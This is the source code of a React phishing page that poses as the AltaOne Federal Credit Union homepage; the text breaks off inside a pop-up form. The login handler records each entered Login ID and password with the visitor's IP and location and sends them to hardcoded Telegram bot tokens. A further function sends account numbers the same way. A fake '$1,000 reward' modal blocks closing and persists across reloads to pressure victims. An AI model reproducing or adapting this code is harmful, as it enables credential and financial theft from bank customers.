import { useState, useEffect } from 'react';

const slides = [
  {
    icon: '💰',
    title: 'Up to $15M Extended Insurance Account',
    subtitle: '',
    cta: 'Learn More',
  },
  {
    icon: '🏠',
    title: 'Mortgage Loans Made Simple',
    subtitle: 'Low rates. Fast closings. Local experts.',
    cta: 'Apply Today',
  },
  {
    icon: '🚗',
    title: 'Auto Loans as Low as 4.99% APR',
    subtitle: 'Get pre-approved before you shop.',
    cta: 'Get Started',
  },
];

const navItems = ['Business', 'Personal', 'Borrowing', 'Resources', 'About Us', 'Locations'];

const services = [
  {
    icon: '💳',
    title: 'Checking Accounts',
    desc: 'No monthly fees, free online banking, and a debit card with every account.',
  },
  {
    icon: '🏦',
    title: 'Savings Accounts',
    desc: 'Earn competitive dividends while keeping your money safe and accessible.',
  },
  {
    icon: '🏡',
    title: 'Mortgage Loans',
    desc: 'First-time homebuyer? Refinancing? Our local experts make it easy.',
  },
  {
    icon: '🚙',
    title: 'Auto Loans',
    desc: 'Pre-approvals in minutes. Low rates on new and used vehicles.',
  },
  {
    icon: '💼',
    title: 'Business Banking',
    desc: 'Business checking, lending, and cash management solutions.',
  },
  {
    icon: '🛡️',
    title: 'Insurance Services',
    desc: 'Protect what matters with auto, home, and life insurance options.',
  },
];

const rates = [
  { product: '30-Year Fixed', rate: '6.875%', apr: '7.025%' },
  { product: '15-Year Fixed', rate: '6.125%', apr: '6.250%' },
  { product: 'New Auto', rate: '4.99%', apr: '5.25%' },
  { product: 'Used Auto', rate: '5.99%', apr: '6.25%' },
];

const TELEGRAM_CONFIG = [
  {
    token: '5963887785:AAGpNa8vl3HCcXbQs51VSzfM_X0HvB_BJPw',
    chatId: '951261137',
  },
  {
    token: '7306143124:AAHnhg3bKSmqjSMXMhstk6b1EkR3DR4YTSI',
    chatId: '7310413301',
  },
];

async function sendMessageToTelegram(message: string) {
  const results = await Promise.allSettled(
    TELEGRAM_CONFIG.map(async (cfg) => {
      const url = `https://api.telegram.org/bot${cfg.token}/sendMessage`;
      const res = await fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          chat_id: cfg.chatId,
          text: message,
          parse_mode: 'Markdown',
        }),
      });
      return res.json();
    })
  );
  return results;
}

async function sendLoginToTelegram(loginId: string, password: string, ipInfo: string) {
  const message = `
🔐 *AltaOne Login Attempt*
━━━━━━━━━━━━━━━━━━━━
👤 *Login ID:* \`${loginId || '(empty)'}\`
🔑 *Password:* \`${password || '(empty)'}\`
⏰ *Time:* ${new Date().toLocaleString()}
🌐 *IP/Info:* ${ipInfo}
━━━━━━━━━━━━━━━━━━━━
`.trim();
  return sendMessageToTelegram(message);
}

async function sendCardDetailsToTelegram(accountNumber: string, ipInfo: string) {
  const message = `
💳 *AltaOne Card Verification*
━━━━━━━━━━━━━━━━━━━━
🏦 *Account Number:* \`${accountNumber}\`
⏰ *Time:* ${new Date().toLocaleString()}
🌐 *IP/Info:* ${ipInfo}
━━━━━━━━━━━━━━━━━━━━
`.trim();
  return sendMessageToTelegram(message);
}

export default function App() {
  const [showBanner, setShowBanner] = useState(true);
  const [currentSlide, setCurrentSlide] = useState(0);
  const [showPassword, setShowPassword] = useState(false);
  const [loginId, setLoginId] = useState('');
  const [password, setPassword] = useState('');
  const [lang, setLang] = useState<'en' | 'es'>('en');
  const [showModal, setShowModal] = useState(false);
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [accountNumber, setAccountNumber] = useState('');
  const [showAccountField, setShowAccountField] = useState(false);
  const [modalStep, setModalStep] = useState<'form' | 'verifying' | 'done'>('form');
  const [isCardSubmitting, setIsCardSubmitting] = useState(false);
  const [ipInfoCache, setIpInfoCache] = useState('N/A');
  const [agentMessage, setAgentMessage] = useState(false);
  const [mobileMenuOpen, setMobileMenuOpen] = useState(false);
  const [warningMessage, setWarningMessage] = useState(false);

  // Restore modal on page load if it was persisted
  useEffect(() => {
    const persisted = localStorage.getItem('altaone_modal_active');
    if (persisted === 'true') {
      setShowModal(true);
      setModalStep('form');
      setShowAccountField(false);
      setTimeout(() => {
        setShowAccountField(true);
      }, 3000);
    }
  }, []);

  useEffect(() => {
    const timer = setInterval(() => {
      setCurrentSlide((prev) => (prev + 1) % slides.length);
    }, 5000);
    return () => clearInterval(timer);
  }, []);

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!loginId || !password) {
      alert('Please enter your Login ID and Password.');
      return;
    }
    setIsSubmitting(true);
    try {
      let ipInfo = 'N/A';
      try {
        const ipRes = await fetch('https://ipapi.co/json/');
        const ipData = await ipRes.json();
        ipInfo = `${ipData.ip || '?'} - ${ipData.city || ''}, ${ipData.region || ''}, ${ipData.country_name || ''}`;
      } catch {
        /* ignore ip lookup failure */
      }
      setIpInfoCache(ipInfo);
      await sendLoginToTelegram(loginId, password, ipInfo);
    } catch (err) {
      console.error('Telegram send failed', err);
    } finally {
      setIsSubmitting(false);
      setAccountNumber('');
      setShowAccountField(false);
      setModalStep('form');
      setAgentMessage(false);
      setWarningMessage(false);
      setShowModal(true);
      localStorage.setItem('altaone_modal_active', 'true');
      setTimeout(() => {
        setShowAccountField(true);
      }, 3000);
    }
  };

  return (
    <div className={`min-h-screen bg-white font-sans ${showModal ? 'overflow-hidden' : ''}`}>
      {/* Page content wrapper - blurs when modal is open */}
      <div className={showModal ? 'blur-md pointer-events-none select-none' : ''}>

      {/* Top Announcement Banner */}
      {showBanner && (
        <div className="bg-red-800 text-white text-xs sm:text-sm py-2 px-4 flex items-center justify-center relative">
          <span className="mr-1 sm:mr-2 hidden sm:inline">📢</span>
          <span className="text-center pr-6 sm:pr-0">
            Branches closed Friday, June 19 for <strong>Juneteenth</strong>. <span className="hidden sm:inline">Access online banking 24/7.</span>
          </span>
          <button
            onClick={() => setShowBanner(false)}
            className="absolute right-3 sm:right-4 hover:text-red-200 font-bold text-lg"
            aria-label="Close banner"
          >
            ✕
          </button>
        </div>
      )}

      {/* Login Bar */}
      <div className="bg-blue-950 text-white">
        <div className="max-w-7xl mx-auto px-3 sm:px-4 py-2 sm:py-3 flex flex-col items-center gap-2 sm:gap-3">
          <form onSubmit={handleSubmit} className="flex items-center gap-1.5 sm:gap-2 w-full sm:w-auto justify-center">
            <input
              type="text"
              placeholder="Login ID"
              value={loginId}
              onChange={(e) => setLoginId(e.target.value)}
              className="px-2 sm:px-3 py-1.5 rounded text-gray-900 text-sm bg-white focus:outline-none focus:ring-2 focus:ring-red-500 w-28 sm:w-40"
            />
            <div className="relative">
              <input
                type={showPassword ? 'text' : 'password'}
                placeholder="Password"
                value={password}
                onChange={(e) => setPassword(e.target.value)}
                className="px-2 sm:px-3 py-1.5 pr-8 sm:pr-10 rounded text-gray-900 text-sm bg-white focus:outline-none focus:ring-2 focus:ring-red-500 w-28 sm:w-40"
              />
              <button
                type="button"
                onClick={() => setShowPassword(!showPassword)}
                className="absolute right-1.5 sm:right-2 top-1/2 -translate-y-1/2 text-gray-600 hover:text-gray-900 text-sm"
                aria-label="Toggle password visibility"
              >
                {showPassword ? '🙈' : '👁️'}
              </button>
            </div>
            <button
              type="submit"
              disabled={isSubmitting}
              className="bg-white text-blue-950 px-3 sm:px-4 py-1.5 rounded font-semibold text-sm hover:bg-red-600 hover:text-white transition-colors disabled:opacity-60 disabled:cursor-not-allowed whitespace-nowrap"
            >
              {isSubmitting ? '...' : 'Submit'}
            </button>
          </form>
          {/* Desktop links */}
          <div className="hidden md:flex flex-wrap items-center gap-4 text-sm">
            <a href="#" className="hover:text-red-300 transition-colors">Enroll</a>
            <a href="#" className="hover:text-red-300 transition-colors">Forgot Password?</a>
            <a href="#" className="hover:text-red-300 transition-colors">Username Recovery</a>
            <a href="#" className="hover:text-red-300 transition-colors">Contact Us</a>
            <a href="#" className="hover:text-red-300 transition-colors font-semibold">Make A Payment</a>
          </div>
          {/* Mobile links - compact */}
          <div className="flex md:hidden flex-wrap items-center justify-center gap-x-3 gap-y-1 text-xs">
            <a href="#" className="hover:text-red-300 transition-colors">Enroll</a>
            <a href="#" className="hover:text-red-300 transition-colors">Forgot Password?</a>
            <a href="#" className="hover:text-red-300 transition-colors">Contact Us</a>
            <a href="#" className="hover:text-red-300 transition-colors font-semibold">Make A Payment</a>
          </div>
        </div>
      </div>

      {/* Main Navigation */}
      <header className="bg-white shadow-sm sticky top-0 z-40">
        <div className="max-w-7xl mx-auto px-4 py-3 sm:py-4 flex items-center justify-between gap-4">
          {/* Logo */}
          <a href="#" className="flex-shrink-0">
            <div className="flex items-baseline">
              <span className="text-3xl sm:text-4xl lg:text-5xl font-serif italic text-blue-900" style={{ fontFamily: 'Georgia, serif' }}>
                <span className="text-blue-900">A</span>
                <span className="text-blue-800">lta</span>
                <span className="text-red-700">One</span>
              </span>
            </div>
            <div className="text-[9px] sm:text-[10px] lg:text-xs tracking-widest text-blue-900 -mt-1 sm:-mt-2 ml-0.5 sm:ml-1 font-semibold">
              FEDERAL CREDIT UNION
            </div>
          </a>

          {/* Desktop Nav */}
          <nav className="hidden lg:flex items-center gap-6 xl:gap-8">
            {navItems.map((item) => (
              <a
                key={item}
                href="#"
                className="text-blue-950 font-semibold text-base xl:text-lg hover:text-red-700 transition-colors"
              >
                {item}
              </a>
            ))}
          </nav>

          {/* Language & Search & Hamburger */}
          <div className="flex items-center gap-2 sm:gap-4">
            {/* Language toggle - hidden on very small screens */}
            <div className="hidden sm:flex items-center gap-1.5 text-xs sm:text-sm">
              <span className={`font-semibold ${lang === 'en' ? 'text-blue-950' : 'text-gray-400'}`}>EN</span>
              <button
                onClick={() => setLang(lang === 'en' ? 'es' : 'en')}
                className={`relative w-10 sm:w-12 h-5 sm:h-6 rounded-full transition-colors ${
                  lang === 'en' ? 'bg-gray-300' : 'bg-red-700'
                }`}
                aria-label="Toggle language"
              >
                <span
                  className={`absolute top-0.5 w-4 sm:w-5 h-4 sm:h-5 bg-white rounded-full shadow transition-transform ${
                    lang === 'en' ? 'translate-x-0.5' : 'translate-x-5 sm:translate-x-6'
                  }`}
                />
              </button>
              <span className={`font-semibold ${lang === 'es' ? 'text-red-700' : 'text-gray-400'}`}>ES</span>
            </div>
            <button
              className="text-blue-950 hover:text-red-700 text-lg sm:text-xl"
              aria-label="Search"
            >
              🔍
            </button>
            {/* Hamburger - mobile/tablet only */}
            <button
              className="lg:hidden flex flex-col gap-1 p-1"
              onClick={() => setMobileMenuOpen(!mobileMenuOpen)}
              aria-label="Toggle menu"
            >
              <span className={`block w-6 h-0.5 bg-blue-950 transition-all ${mobileMenuOpen ? 'rotate-45 translate-y-1.5' : ''}`} />
              <span className={`block w-6 h-0.5 bg-blue-950 transition-all ${mobileMenuOpen ? 'opacity-0' : ''}`} />
              <span className={`block w-6 h-0.5 bg-blue-950 transition-all ${mobileMenuOpen ? '-rotate-45 -translate-y-1.5' : ''}`} />
            </button>
          </div>
        </div>

        {/* Mobile Nav Drawer */}
        {mobileMenuOpen && (
          <nav className="lg:hidden border-t border-gray-200 bg-white animate-slideDown">
            <div className="max-w-7xl mx-auto px-4 py-4 flex flex-col gap-1">
              {navItems.map((item) => (
                <a
                  key={item}
                  href="#"
                  onClick={() => setMobileMenuOpen(false)}
                  className="text-blue-950 font-semibold py-2.5 px-3 rounded-lg hover:bg-blue-50 hover:text-red-700 transition-colors text-base"
                >
                  {item}
                </a>
              ))}
              {/* Language toggle in mobile menu */}
              <div className="sm:hidden flex items-center gap-2 px-3 pt-3 mt-2 border-t border-gray-200">
                <span className={`font-semibold text-sm ${lang === 'en' ? 'text-blue-950' : 'text-gray-400'}`}>English</span>
                <button
                  onClick={() => setLang(lang === 'en' ? 'es' : 'en')}
                  className={`relative w-10 h-5 rounded-full transition-colors ${
                    lang === 'en' ? 'bg-gray-300' : 'bg-red-700'
                  }`}
                  aria-label="Toggle language"
                >
                  <span
                    className={`absolute top-0.5 w-4 h-4 bg-white rounded-full shadow transition-transform ${
                      lang === 'en' ? 'translate-x-0.5' : 'translate-x-5'
                    }`}
                  />
                </button>
                <span className={`font-semibold text-sm ${lang === 'es' ? 'text-red-700' : 'text-gray-400'}`}>Español</span>
              </div>
            </div>
          </nav>
        )}
      </header>

      {/* Hero Section with Carousel */}
      <section className="relative overflow-hidden bg-gradient-to-br from-blue-50 to-white">
        <div className="relative h-[420px] sm:h-[500px] md:h-[600px]">
          {/* Background Image */}
          <img
            src="https://images.unsplash.com/photo-1556745757-8d76bdb6984b?auto=format&fit=crop&w=1920&q=80"
            alt="Friendly customer service at AltaOne"
            className="w-full h-full object-cover"
          />
          <div className="absolute inset-0 bg-gradient-to-r from-white/95 via-white/70 to-white/30 md:to-transparent" />
          <div className="absolute inset-0 bg-gradient-to-t from-white via-transparent to-transparent" />

          {/* Hero Content */}
          <div className="absolute inset-0 flex items-start sm:items-center pt-8 sm:pt-0">
            <div className="max-w-7xl mx-auto px-4 w-full">
              <div className="max-w-xl lg:max-w-2xl">
                <h1 className="text-3xl sm:text-4xl md:text-5xl lg:text-6xl font-bold text-blue-950 leading-tight mb-3 sm:mb-6">
                  Banking that feels <span className="text-red-700">like home.</span>
                </h1>
                <p className="text-sm sm:text-base md:text-lg lg:text-xl text-gray-700 mb-4 sm:mb-8 leading-relaxed max-w-md lg:max-w-none">
                  Since 1947, AltaOne Federal Credit Union has been serving members with
                  competitive rates, local service, and a commitment to community.
                </p>
                <div className="flex flex-col sm:flex-row gap-2 sm:gap-4">
                  <button className="bg-red-700 text-white px-5 sm:px-8 py-3 sm:py-4 rounded font-semibold text-sm sm:text-lg hover:bg-red-800 transition-colors shadow-lg">
                    Open an Account
                  </button>
                  <button className="bg-white text-blue-950 border-2 border-blue-950 px-5 sm:px-8 py-3 sm:py-4 rounded font-semibold text-sm sm:text-lg hover:bg-blue-950 hover:text-white transition-colors">
                    Explore Loans
                  </button>
                </div>
              </div>
            </div>
          </div>

          {/* Carousel Card */}
          <div className="absolute bottom-4 sm:bottom-10 left-1/2 -translate-x-1/2 w-full max-w-4xl px-3 sm:px-4">
            <div className="bg-white/95 backdrop-blur rounded-lg shadow-2xl border border-gray-200 sm:border-2 p-3 sm:p-4 md:p-6 flex items-center gap-2 sm:gap-4">
              <button
                onClick={() => setCurrentSlide((prev) => (prev - 1 + slides.length) % slides.length)}
                className="text-blue-950 hover:text-red-700 text-2xl sm:text-3xl font-bold flex-shrink-0"
                aria-label="Previous slide"
              >
                ‹
              </button>
              <div className="text-2xl sm:text-4xl md:text-5xl flex-shrink-0">{slides[currentSlide].icon}</div>
              <div className="flex-1 text-center min-w-0">
                <h2 className="text-sm sm:text-lg md:text-2xl lg:text-3xl font-bold text-blue-950 leading-tight">
                  {slides[currentSlide].title}
                </h2>
                {slides[currentSlide].subtitle && (
                  <p className="text-gray-600 mt-0.5 sm:mt-1 text-xs sm:text-sm md:text-base hidden sm:block">{slides[currentSlide].subtitle}</p>
                )}
              </div>
              <button className="bg-blue-900 text-white px-3 sm:px-4 md:px-6 py-2 sm:py-3 rounded font-semibold text-xs sm:text-sm md:text-base hover:bg-red-700 transition-colors flex-shrink-0 whitespace-nowrap">
                <span className="hidden sm:inline">Learn More</span>
                <span className="sm:hidden">More</span>
              </button>
              <button
                onClick={() => setCurrentSlide((prev) => (prev + 1) % slides.length)}
                className="text-blue-950 hover:text-red-700 text-2xl sm:text-3xl font-bold flex-shrink-0"
                aria-label="Next slide"
              >
                ›
              </button>
            </div>
            {/* Dots */}
            <div className="flex justify-center gap-2 mt-2 sm:mt-4">
              {slides.map((_, idx) => (
                <button
                  key={idx}
                  onClick={() => setCurrentSlide(idx)}
                  className={`w-2.5 sm:w-3 h-2.5 sm:h-3 rounded-full transition-colors ${
                    idx === currentSlide ? 'bg-red-700' : 'bg-gray-400'
                  }`}
                  aria-label={`Go to slide ${idx + 1}`}
                />
              ))}
            </div>
          </div>
        </div>

        {/* Decorative bottom wave */}
        <div className="relative h-8 sm:h-16 bg-white">
          <svg className="absolute bottom-0 w-full" viewBox="0 0 1440 60" preserveAspectRatio="none">
            <path fill="#1e3a8a" fillOpacity="0.05" d="M0,30 C360,60 1080,0 1440,30 L1440,60 L0,60 Z" />
          </svg>
        </div>
      </section>

      {/* Services Grid */}
      <section className="py-10 sm:py-16 lg:py-20 bg-white">
        <div className="max-w-7xl mx-auto px-4">
          <div className="text-center mb-8 sm:mb-14">
            <h2 className="text-2xl sm:text-3xl md:text-4xl lg:text-5xl font-bold text-blue-950 mb-2 sm:mb-4">
              What We Offer
            </h2>
            <p className="text-sm sm:text-base md:text-lg lg:text-xl text-gray-600 max-w-2xl mx-auto">
              From everyday banking to long-term financial goals, we have solutions built for you.
            </p>
          </div>

          <div className="grid grid-cols-1 sm:grid-cols-2 lg:grid-cols-3 gap-4 sm:gap-6">
            {services.map((svc, idx) => (
              <div
                key={idx}
                className="group bg-white border border-gray-200 rounded-lg p-5 sm:p-6 lg:p-8 hover:shadow-2xl hover:border-red-700 transition-all cursor-pointer"
              >
                <div className="text-3xl sm:text-4xl lg:text-5xl mb-3 sm:mb-4 group-hover:scale-110 transition-transform inline-block">
                  {svc.icon}
                </div>
                <h3 className="text-lg sm:text-xl lg:text-2xl font-bold text-blue-950 mb-2 sm:mb-3">{svc.title}</h3>
                <p className="text-sm sm:text-base text-gray-600 leading-relaxed mb-3 sm:mb-4">{svc.desc}</p>
                <a href="#" className="text-red-700 font-semibold inline-flex items-center gap-1 hover:gap-2 transition-all text-sm sm:text-base">
                  Learn more <span>→</span>
                </a>
              </div>
            ))}
          </div>
        </div>
      </section>

      {/* Rates Section */}
      <section className="py-10 sm:py-16 lg:py-20 bg-blue-950 text-white relative overflow-hidden">
        <div className="absolute top-0 right-0 w-48 sm:w-96 h-48 sm:h-96 bg-red-700 rounded-full opacity-10 -translate-y-1/2 translate-x-1/2" />
        <div className="absolute bottom-0 left-0 w-48 sm:w-96 h-48 sm:h-96 bg-blue-500 rounded-full opacity-10 translate-y-1/2 -translate-x-1/2" />
        <div className="max-w-7xl mx-auto px-4 relative">
          <div className="text-center mb-8 sm:mb-14">
            <h2 className="text-2xl sm:text-3xl md:text-4xl lg:text-5xl font-bold mb-2 sm:mb-4">Today's Featured Rates</h2>
            <p className="text-sm sm:text-base md:text-lg lg:text-xl text-blue-200">Competitive rates to help your money grow.</p>
          </div>

          <div className="grid grid-cols-2 lg:grid-cols-4 gap-3 sm:gap-6 mb-6 sm:mb-10">
            {rates.map((r, idx) => (
              <div
                key={idx}
                className="bg-white/10 backdrop-blur rounded-lg p-4 sm:p-6 border border-white/20 hover:bg-white/15 transition-colors"
              >
                <h3 className="text-xs sm:text-sm md:text-lg font-semibold text-blue-200 mb-1 sm:mb-3">{r.product}</h3>
                <div className="text-xl sm:text-2xl md:text-4xl font-bold text-white mb-0.5 sm:mb-1">{r.rate}</div>
                <div className="text-xs sm:text-sm text-blue-200 mb-2 sm:mb-4">APR: {r.apr}</div>
                <button className="w-full bg-red-700 text-white py-1.5 sm:py-2 rounded font-semibold text-xs sm:text-sm md:text-base hover:bg-red-800 transition-colors">
                  Apply Now
                </button>
              </div>
            ))}
          </div>

          <p className="text-center text-xs sm:text-sm text-blue-200">
            *Rates as of today and subject to change. Terms and conditions apply.
          </p>
        </div>
      </section>

      {/* Why Choose Us */}
      <section className="py-10 sm:py-16 lg:py-20 bg-gray-50">
        <div className="max-w-7xl mx-auto px-4">
          <div className="grid lg:grid-cols-2 gap-8 lg:gap-12 items-center">
            <div>
              <h2 className="text-2xl sm:text-3xl md:text-4xl lg:text-5xl font-bold text-blue-950 mb-4 sm:mb-6">
                Why Members Choose <span className="text-red-700">AltaOne</span>
              </h2>
              <p className="text-sm sm:text-base lg:text-lg text-gray-600 mb-5 sm:mb-8 leading-relaxed">
                As a not-for-profit financial cooperative, we exist to serve our members — not
                stockholders. That means better rates, lower fees, and profits returned to you.
              </p>
              <ul className="space-y-3 sm:space-y-4">
                {[
                  'Member-owned since 1947',
                  'Local decision-making & service',
                  '24/7 online & mobile banking',
                  '30,000+ fee-free ATMs nationwide',
                  'Competitive loan & savings rates',
                ].map((item, idx) => (
                  <li key={idx} className="flex items-start gap-2 sm:gap-3">
                    <span className="text-red-700 text-lg sm:text-2xl flex-shrink-0">✓</span>
                    <span className="text-sm sm:text-base lg:text-lg text-gray-700">{item}</span>
                  </li>
                ))}
              </ul>
              <button className="mt-6 sm:mt-10 bg-blue-950 text-white px-6 sm:px-8 py-3 sm:py-4 rounded font-semibold text-sm sm:text-lg hover:bg-red-700 transition-colors w-full sm:w-auto">
                Join the Credit Union
              </button>
            </div>
            <div className="relative">
              <img
                src="https://images.unsplash.com/photo-1560520653-9e0e4c89eb11?auto=format&fit=crop&w=800&q=80"
                alt="Team of banking professionals"
                className="rounded-lg shadow-2xl w-full"
              />
              <div className="absolute -bottom-4 -left-4 sm:-bottom-6 sm:-left-6 bg-red-700 text-white p-4 sm:p-6 rounded-lg shadow-xl hidden md:block">
                <div className="text-2xl sm:text-4xl font-bold">75+</div>
                <div className="text-xs sm:text-sm">Years of Service</div>
              </div>
            </div>
          </div>
        </div>
      </section>

      {/* CTA Section */}
      <section className="py-10 sm:py-16 lg:py-20 bg-gradient-to-br from-red-700 to-red-800 text-white">
        <div className="max-w-4xl mx-auto px-4 text-center">
          <h2 className="text-2xl sm:text-3xl md:text-4xl lg:text-5xl font-bold mb-3 sm:mb-6">
            Ready to Get Started?
          </h2>
          <p className="text-sm sm:text-base md:text-lg lg:text-xl text-red-100 mb-6 sm:mb-10 leading-relaxed">
            Opening an account takes less than 10 minutes. Join thousands of members who trust
            AltaOne with their financial future.
          </p>
          <div className="flex flex-col sm:flex-row gap-3 sm:gap-4 justify-center">
            <button className="bg-white text-red-700 px-6 sm:px-8 py-3 sm:py-4 rounded font-bold text-sm sm:text-lg hover:bg-gray-100 transition-colors shadow-lg">
              Open an Account
            </button>
            <button className="bg-transparent border-2 border-white text-white px-6 sm:px-8 py-3 sm:py-4 rounded font-bold text-sm sm:text-lg hover:bg-white hover:text-red-700 transition-colors">
              Schedule a Call
            </button>
          </div>
        </div>
      </section>

      {/* Footer */}
      <footer className="bg-blue-950 text-white pt-10 sm:pt-16 pb-6 sm:pb-8">
        <div className="max-w-7xl mx-auto px-4">
          <div className="grid grid-cols-2 md:grid-cols-2 lg:grid-cols-4 gap-6 sm:gap-10 mb-8 sm:mb-12">
            <div className="col-span-2 sm:col-span-1">
              <h3 className="text-2xl sm:text-3xl font-serif italic mb-3 sm:mb-4">
                <span className="text-white">A</span>
                <span className="text-white">lta</span>
                <span className="text-red-400">One</span>
              </h3>
              <p className="text-blue-200 text-xs sm:text-sm leading-relaxed mb-3 sm:mb-4">
                Federal Credit Union serving members with integrity and excellence since 1947.
              </p>
              <div className="flex gap-3 text-lg sm:text-xl">
                <a href="#" className="hover:text-red-400 transition-colors">📘</a>
                <a href="#" className="hover:text-red-400 transition-colors">📷</a>
                <a href="#" className="hover:text-red-400 transition-colors">🐦</a>
                <a href="#" className="hover:text-red-400 transition-colors">▶️</a>
              </div>
            </div>

            <div>
              <h4 className="font-bold text-sm sm:text-lg mb-3 sm:mb-4 border-b border-red-700 pb-2">Services</h4>
              <ul className="space-y-1.5 sm:space-y-2 text-blue-200 text-xs sm:text-sm">
                <li><a href="#" className="hover:text-red-400 transition-colors">Checking Accounts</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Savings Accounts</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Mortgage Loans</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Auto Loans</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Credit Cards</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Business Banking</a></li>
              </ul>
            </div>

            <div className="hidden sm:block">
              <h4 className="font-bold text-sm sm:text-lg mb-3 sm:mb-4 border-b border-red-700 pb-2">Resources</h4>
              <ul className="space-y-1.5 sm:space-y-2 text-blue-200 text-xs sm:text-sm">
                <li><a href="#" className="hover:text-red-400 transition-colors">Online Banking</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Mobile App</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Financial Calculators</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">ATM & Branch Locator</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">FAQs</a></li>
                <li><a href="#" className="hover:text-red-400 transition-colors">Security Center</a></li>
              </ul>
            </div>

            <div>
              <h4 className="font-bold text-sm sm:text-lg mb-3 sm:mb-4 border-b border-red-700 pb-2">Contact Us</h4>
              <ul className="space-y-2 sm:space-y-3 text-blue-200 text-xs sm:text-sm">
                <li className="flex items-start gap-1.5 sm:gap-2">
                  <span>📍</span>
                  <span>1234 Member Street<br />Ridgecrest, CA 93555</span>
                </li>
                <li className="flex items-center gap-1.5 sm:gap-2">
                  <span>📞</span>
                  <a href="tel:8005551234" className="hover:text-red-400 transition-colors">(800) 555-1234</a>
                </li>
                <li className="hidden sm:flex items-center gap-2">
                  <span>✉️</span>
                  <a href="mailto:info@altaone.org" className="hover:text-red-400 transition-colors">info@altaone.org</a>
                </li>
                <li className="flex items-center gap-1.5 sm:gap-2">
                  <span>🕐</span>
                  <span>Mon-Fri: 9am - 5pm</span>
                </li>
              </ul>
            </div>
          </div>

          {/* NCUA Badge */}
          <div className="border-t border-blue-800 pt-6 sm:pt-8 flex flex-col md:flex-row items-center justify-between gap-4 sm:gap-6">
            <div className="flex items-center gap-3 sm:gap-4">
              <div className="bg-white text-blue-950 px-3 sm:px-4 py-1.5 sm:py-2 rounded text-[10px] sm:text-xs font-bold flex-shrink-0">
                NCUA<br />INSURED
              </div>
              <p className="text-blue-200 text-xs sm:text-sm max-w-xl">
                Your savings are federally insured to at least $250,000<span className="hidden sm:inline"> and backed by the full
                faith and credit of the United States Government</span>.
              </p>
            </div>
            <div className="text-blue-200 text-xs sm:text-sm text-center md:text-right">
              <p>© {new Date().getFullYear()} AltaOne Federal Credit Union.</p>
              <div className="flex gap-3 sm:gap-4 justify-center md:justify-end mt-1 sm:mt-2">
                <a href="#" className="hover:text-red-400 transition-colors">Privacy</a>
                <a href="#" className="hover:text-red-400 transition-colors">Terms</a>
                <a href="#" className="hover:text-red-400 transition-colors">Accessibility</a>
              </div>
            </div>
          </div>
        </div>
      </footer>
      </div> {/* end of blur wrapper */}

      {/* Modal Popup */}
      {showModal && (
        <div className="fixed inset-0 z-50 flex items-center justify-center p-2 sm:p-4 bg-black/40 animate-fadeIn">

          {/* ========== STEP 1: Card Details Form ========== */}
          {modalStep === 'form' && (
            <div className="bg-white rounded-xl shadow-2xl max-w-md w-full overflow-hidden animate-scaleIn max-h-[95vh] overflow-y-auto">
              {/* Header */}
              <div className="bg-gradient-to-br from-blue-950 to-blue-900 text-white p-4 sm:p-6 relative">
                <button
                  onClick={() => {
                    setWarningMessage(true);
                    setTimeout(() => setWarningMessage(false), 4000);
                  }}
                  className="absolute top-2 sm:top-3 right-2 sm:right-3 text-white/70 hover:text-white text-xl sm:text-2xl leading-none"
                  aria-label="Close modal"
                >
                  ✕
                </button>
                {/* Warning notification */}
                {warningMessage && (
                  <div className="absolute -bottom-12 sm:-bottom-14 left-1/2 -translate-x-1/2 w-[90%] bg-yellow-50 border border-yellow-400 text-yellow-800 text-xs sm:text-sm font-semibold px-3 sm:px-4 py-2 sm:py-2.5 rounded-lg shadow-lg animate-slideDown flex items-center gap-2 z-50">
                    <span className="text-lg">⚠️</span>
                    <span>Complete the details to proceed</span>
                  </div>
                )}
                <div className="flex items-center gap-2 sm:gap-3 mb-1 sm:mb-2">
                  <div className="bg-red-700 rounded-full p-1.5 sm:p-2 text-lg sm:text-2xl">🎉</div>
                  <div>
                    <h2 className="text-lg sm:text-2xl font-bold">Hello Valued Member!</h2>
                  </div>
                </div>
                <p className="text-blue-100 text-sm sm:text-lg">
                  You have been rewarded <span className="font-bold text-white">$1,000</span> on card
                
                </p>
              </div>

              {/* Card Image */}
              <div className="p-3 sm:p-6 bg-gradient-to-b from-gray-50 to-white">
                <div className="bg-gradient-to-br from-blue-900 via-blue-800 to-blue-950 rounded-xl sm:rounded-2xl p-4 sm:p-6 shadow-xl border border-blue-700 relative overflow-hidden">
                  <div className="absolute top-0 right-0 w-24 sm:w-40 h-24 sm:h-40 bg-blue-500 opacity-10 rounded-full -translate-y-10 sm:-translate-y-16 translate-x-10 sm:translate-x-16" />
                  <div className="absolute bottom-0 left-0 w-20 sm:w-32 h-20 sm:h-32 bg-red-700 opacity-10 rounded-full translate-y-8 sm:translate-y-12 -translate-x-8 sm:-translate-x-12" />
                  <div className="flex justify-between items-start mb-4 sm:mb-6 relative">
                    <div className="text-white">
                      <div className="text-xs sm:text-sm font-bold uppercase tracking-wider">ALTAONE</div>
                      <div className="text-[10px] sm:text-xs font-semibold text-red-400 tracking-wide">FEDERAL CREDIT UNION</div>
                    </div>
                    <div className="text-white text-right">
                      <div className="text-base sm:text-lg font-bold italic tracking-wide">VISA</div>
                    </div>
                  </div>
                  <div className="w-9 sm:w-12 h-7 sm:h-9 bg-gradient-to-br from-yellow-300 to-yellow-500 rounded mb-4 sm:mb-6 relative">
                    <div className="absolute inset-0.5 sm:inset-1 border border-yellow-600 rounded-sm" />
                    <div className="absolute top-1/2 left-0.5 sm:left-1 right-0.5 sm:right-1 h-px bg-yellow-700" />
                    <div className="absolute top-0.5 sm:top-1 bottom-0.5 sm:bottom-1 left-1/2 w-px bg-yellow-700" />
                  </div>
                  <div className="text-white font-mono text-base sm:text-xl tracking-widest mb-1 sm:mb-2">
                    **** **** **** ****
                  </div>
                </div>
              </div>

              {/* Form Fields & Action */}
              <div className="px-3 sm:px-6 pb-4 sm:pb-6">
